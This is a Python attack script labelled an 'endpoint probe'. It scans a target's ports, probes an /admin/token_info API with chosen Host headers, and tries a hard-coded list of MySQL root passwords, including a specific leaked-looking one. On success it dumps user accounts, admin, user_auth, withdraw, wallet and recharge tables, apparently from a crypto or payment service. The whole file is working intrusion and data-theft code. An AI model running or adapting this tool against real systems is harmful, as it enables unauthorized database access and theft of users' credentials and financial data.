#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Endpoint probe v2: multi-attempt TCP state classification (open/refused/timeout),
HTTP/1.1 vhost checks, optional full port scan, optional read-only MySQL dump.
Usage: probe_v2.py <host> <ports_csv> <hosts_csv> <mysql:0|1> [scan:0|1]
"""
import socket, sys, time, ssl, json, hashlib, re, decimal, datetime, concurrent.futures

HOST = sys.argv[1]
PORTS = [int(x) for x in sys.argv[2].split(",") if x.strip()]
VHOSTS = [x for x in (sys.argv[3].split(",") if len(sys.argv) > 3 else []) if x]
DO_MYSQL = (len(sys.argv) > 4 and sys.argv[4] == "1")
DO_SCAN = (len(sys.argv) > 5 and sys.argv[5] == "1")

CREDS = [
    ("root", "27f7406ebc0fe8f8@"),
    ("root", "27f7406ebc0fe8f8"),
    ("root", "root"),
    ("root", "123456"),
    ("root", "666888"),
]


def P(*a):
    print(*a, flush=True)


def jd(v):
    if isinstance(v, (bytes, bytearray)):
        try:
            return v.decode("utf-8")
        except Exception:
            return v.hex()
    if isinstance(v, (decimal.Decimal, datetime.datetime, datetime.date, datetime.timedelta)):
        return str(v)
    if isinstance(v, (set, frozenset)):
        return list(v)
    return v


def classify(port, timeout=4.0):
    t0 = time.time()
    try:
        s = socket.create_connection((HOST, port), timeout=timeout)
        s.close()
        return "open", round(time.time() - t0, 3), None
    except ConnectionRefusedError as e:
        return "refused", round(time.time() - t0, 3), str(e)
    except socket.timeout:
        return "timeout", round(time.time() - t0, 3), "timed out"
    except Exception as e:
        return "error", round(time.time() - t0, 3), repr(e)


def http_raw(port, host_header, path, timeout=8.0, use_tls=False, sni=None):
    t0 = time.time()
    out = {"port": port, "host": host_header, "path": path}
    try:
        s = socket.create_connection((HOST, port), timeout=timeout)
        if use_tls:
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            s = ctx.wrap_socket(s, server_hostname=(sni or host_header))
        s.settimeout(timeout)
        req = ("GET %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
               "AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36\r\n"
               "Accept: text/html,application/xhtml+xml,application/json;q=0.9,*/*;q=0.8\r\n"
               "Accept-Language: zh-CN,zh;q=0.9,en;q=0.8\r\n"
               "Connection: close\r\n\r\n" % (path, host_header))
        s.sendall(req.encode())
        buf = b""
        while len(buf) < 262144:
            try:
                chunk = s.recv(65536)
            except socket.timeout:
                break
            if not chunk:
                break
            buf += chunk
        s.close()
        out["elapsed"] = round(time.time() - t0, 2)
        if not buf:
            out["error"] = "empty_response"
            return out
        head, _, body = buf.partition(b"\r\n\r\n")
        lines = head.split(b"\r\n")
        out["status_line"] = lines[0].decode("latin1", "replace")
        out["headers"] = [l.decode("latin1", "replace") for l in lines[1:]][:20]
        out["body_len"] = len(body)
        out["body_md5"] = hashlib.md5(body).hexdigest()
        m = re.search(rb"<title[^>]*>(.*?)</title>", body, re.I | re.S)
        out["title"] = m.group(1).decode("utf-8", "replace")[:120] if m else None
        out["body_head"] = body[:160].decode("utf-8", "replace")
    except Exception as e:
        out["elapsed"] = round(time.time() - t0, 2)
        out["error"] = repr(e)
    return out


P("== [0] egress ==")
import urllib.request
for url in ("https://api.ipify.org", "https://ipinfo.io/json"):
    try:
        r = urllib.request.urlopen(url, timeout=8).read().decode("utf-8", "replace")
        P("EGRESS %s -> %s" % (url, r.replace("\n", " ")[:400]))
    except Exception as e:
        P("EGRESS_ERR %s %r" % (url, e))

P("== [1] tcp state classification host=%s attempts=2 timeout=4s ==" % HOST)
states = {}
for port in PORTS:
    res = []
    for k in range(2):
        st, dt, err = classify(port, 4.0)
        res.append((st, dt))
        if k == 0 and st == "timeout":
            continue  # one slow timeout is enough for dropped ports
        time.sleep(0.3)
    st0, dt0 = res[0]
    states[port] = st0
    P("TCP port=%d state=%s times=%s" % (port, st0, ",".join("%s@%.2f" % (a, b) for a, b in res)))

# greeting attempt if anything on 3306 answered open
greet = {}
if states.get(3306) == "open":
    try:
        s = socket.create_connection((HOST, 3306), timeout=8)
        s.settimeout(6)
        buf = s.recv(512)
        P("MYSQL_BANNER len=%d hex=%s ascii=%r" % (len(buf), buf[:120].hex(), buf[:80]))
        if len(buf) >= 5 and buf[0] == len(buf) - 4:
            greet[3306] = buf
        s.close()
    except Exception as e:
        P("MYSQL_BANNER_ERR %r" % (e,))

P("== [2] HTTP probes on :80 ==")
for h in (VHOSTS or ["localhost"]):
    for path in ("/", "/admin/token_info?p=%7B%22sid%22%3A%22k%22%7D"):
        r = http_raw(80, h, path, timeout=8.0)
        P("HTTP80 host=%s path=%s -> %s" % (h, path, json.dumps(r, ensure_ascii=False)))

if states.get(443) == "open":
    P("== [3] HTTP on :443 ==")
    for h in (VHOSTS or ["localhost"])[:3]:
        r = http_raw(443, h, "/", timeout=8.0, use_tls=True, sni=h)
        P("HTTP443 host=%s path=/ -> %s" % (h, json.dumps(r, ensure_ascii=False, default=str)))

if states.get(8080) == "open":
    P("== [4] :8080 admin API probes ==")
    for h in ("127.0.0.1", (VHOSTS[0] if VHOSTS else "localhost")):
        for path in ("/", "/admin/token_info?p=%7B%22sid%22%3A%22k%22%7D", "/admin/login"):
            r = http_raw(8080, h, path, timeout=8.0)
            P("HTTP8080 host=%s path=%s -> %s" % (h, path, json.dumps(r, ensure_ascii=False)))

if DO_SCAN:
    P("== [5] full port scan 1-65535 concurrency=384 timeout=1.0s ==")
    t0 = time.time()
    open_ports, refused_ports = [], []

    def chk(p):
        try:
            s = socket.create_connection((HOST, p), timeout=1.0)
            s.close()
            return p, "open"
        except ConnectionRefusedError:
            return p, "refused"
        except Exception:
            return p, "timeout"

    with concurrent.futures.ThreadPoolExecutor(max_workers=384) as ex:
        for p, st in ex.map(chk, range(1, 65536), chunksize=256):
            if st == "open":
                open_ports.append(p)
            elif st == "refused":
                refused_ports.append(p)
    P("SCAN elapsed=%.1f open=%s" % (time.time() - t0, json.dumps(sorted(open_ports))))
    P("SCAN refused_count=%d refused_first200=%s" % (len(refused_ports), json.dumps(sorted(refused_ports)[:200])))

if not (DO_MYSQL and 3306 in greet):
    P("NO_MYSQL_GREETING_ON_3306 states=%s" % json.dumps(states))
    P("DONE")
    sys.exit(0)

payload = greet[3306][4:]
P("mysql_server_version=%s" % payload[1:].split(b"\x00", 1)[0].decode("latin1", "replace"))
import pymysql

conn = None
for i, (u, pw) in enumerate(CREDS):
    for use_tls in (False, True):
        try:
            kw = dict(host=HOST, port=3306, user=u, password=pw, connect_timeout=10,
                      read_timeout=30, write_timeout=30, autocommit=True, charset="utf8mb4")
            if use_tls:
                ctx = ssl.create_default_context()
                ctx.check_hostname = False
                ctx.verify_mode = ssl.CERT_NONE
                kw["ssl"] = ctx
            c = pymysql.connect(**kw)
            P("CRED_HIT idx=%d user=%s pass_len=%d tls=%s server=%s" % (i, u, len(pw), use_tls, c.get_server_info()))
            conn = c
            break
        except Exception as e:
            P("CRED_MISS idx=%d user=%s tls=%s err=%s" % (i, u, use_tls, str(e)[:300]))
    if conn:
        break
if not conn:
    P("NO_CRED_HIT")
    P("DONE")
    sys.exit(0)

cur = conn.cursor()


def try_q(sql, args=None, maxrows=500):
    try:
        cur.execute(sql, args)
        rows = cur.fetchall()
        cols = [d[0] for d in cur.description] if cur.description else []
        P("SQL[%s] cols=%s rows=%d" % (sql, cols, len(rows)))
        for r in rows[:maxrows]:
            P("ROW[%s] %s" % (sql, json.dumps({c: jd(v) for c, v in zip(cols, r)}, ensure_ascii=False, default=str)))
        return cols, rows
    except Exception as e:
        P("SQL_ERR[%s] %r" % (sql, e))
        return None, None


try_q("SELECT VERSION(), @@version_comment, @@hostname, @@port, @@read_only")
try_q("SELECT user, host, plugin FROM mysql.user")
cur.execute("SHOW DATABASES")
dbs = [r[0] for r in cur.fetchall()]
P("DATABASES %s" % json.dumps(dbs, ensure_ascii=False))
SYS_DBS = {"information_schema", "performance_schema", "mysql", "sys"}
for db in dbs:
    if db in SYS_DBS:
        continue
    P("======== DB %s ========" % db)
    try:
        cur.execute("USE `%s`" % db.replace("`", "``"))
        cur.execute("SHOW FULL TABLES")
        tabs = [r[0] for r in cur.fetchall()]
        P("TABLES(%d) %s" % (len(tabs), json.dumps(tabs, ensure_ascii=False)))
        for t in tabs:
            try:
                cur.execute("SELECT COUNT(*) FROM `%s`" % t.replace("`", "``"))
                P("COUNT %s.%s = %s" % (db, t, cur.fetchone()[0]))
            except Exception as e:
                P("COUNT_ERR %s.%s %r" % (db, t, e))
        lower = {n.lower(): n for n in tabs}
        for key, lim in (("users", 500), ("admin", 200), ("user_auth", 300), ("withdraw", 500)):
            t = lower.get(key)
            if t:
                try_q("SHOW COLUMNS FROM `%s`" % t, maxrows=100)
                try_q("SELECT * FROM `%s` LIMIT %d" % (t, lim), maxrows=lim)
        for t in tabs:
            tl = t.lower()
            if any(k in tl for k in ("config", "coin", "currency", "recharge", "wallet", "address", "setting")) \
                    and tl not in ("users", "admin", "user_auth", "withdraw"):
                try_q("SELECT * FROM `%s` LIMIT 200" % t, maxrows=200)
    except Exception as e:
        P("DB_ERR %s %r" % (db, e))

P("DONE_READONLY")
